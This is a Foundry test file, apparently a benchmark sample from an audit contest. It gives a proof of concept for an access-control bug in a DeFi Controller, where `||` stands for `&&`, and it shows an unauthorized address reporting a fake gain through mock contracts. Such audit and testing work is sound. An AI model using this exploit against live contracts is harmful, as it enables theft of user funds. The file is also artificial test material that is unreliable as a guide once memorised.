// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2021-06-gro__H3
// Bug: Controller.distributeStrategyGainLoss checks `index > 0 || index <= N_COINS + 1` instead of `&&`, allowing any non-vault caller (index == 0) to pass.
// Test: Deploys Controller with mock PnL/Buoy/LifeGuard, calls distributeStrategyGainLoss from an unauthorized EOA, and asserts PnL received the fake gain.
pragma solidity ^0.8.0;

import "forge-std/Test.sol";

interface IControllerPoc {
    function setLifeGuard(address _lifeGuard) external;
    function setPnL(address _pnl) external;
    function setReward(address _reward) external;
    function vaultIndexes(address) external view returns (uint256);
    function distributeStrategyGainLoss(uint256 gain, uint256 loss) external;
}

contract PocBuoy {
    function lpToUsd(uint256 inAmount) external pure returns (uint256) {
        return inAmount;
    }

    function updateRatios() external pure returns (bool) {
        return false;
    }
}

contract PocLifeGuard {
    address public buoy;

    constructor(address _buoy) {
        buoy = _buoy;
    }

    function getBuoy() external view returns (address) {
        return buoy;
    }
}

contract PocPnL {
    bool public called;
    uint256 public lastGain;
    uint256 public lastLoss;

    function distributeStrategyGainLoss(
        uint256 gain,
        uint256 loss,
        address
    ) external {
        called = true;
        lastGain = gain;
        lastLoss = loss;
    }
}

contract Controller_poc is Test {
    IControllerPoc controller;
    PocBuoy mockBuoy;
    PocLifeGuard mockLifeGuard;
    PocPnL mockPnL;

    function setUp() public {
        address[3] memory tokens = [address(0x1), address(0x2), address(0x3)];
        uint256[3] memory decimals = [uint256(18), uint256(6), uint256(6)];
        controller = IControllerPoc(
            deployCode(
                "H3_Controller.sol:Controller",
                abi.encode(address(0x10), address(0x20), tokens, decimals)
            )
        );

        mockBuoy = new PocBuoy();
        mockLifeGuard = new PocLifeGuard(address(mockBuoy));
        mockPnL = new PocPnL();

        controller.setLifeGuard(address(mockLifeGuard));
        controller.setPnL(address(mockPnL));
        controller.setReward(address(0xBEEF));
    }

    function test_distributeStrategyGainLoss_unauthorizedCaller() public {
        address attacker = address(0xBAD);
        assertEq(controller.vaultIndexes(attacker), 0);

        vm.prank(attacker);
        controller.distributeStrategyGainLoss(1000e18, 0);

        assertTrue(mockPnL.called());
        assertEq(mockPnL.lastGain(), 1000e18);
    }
}
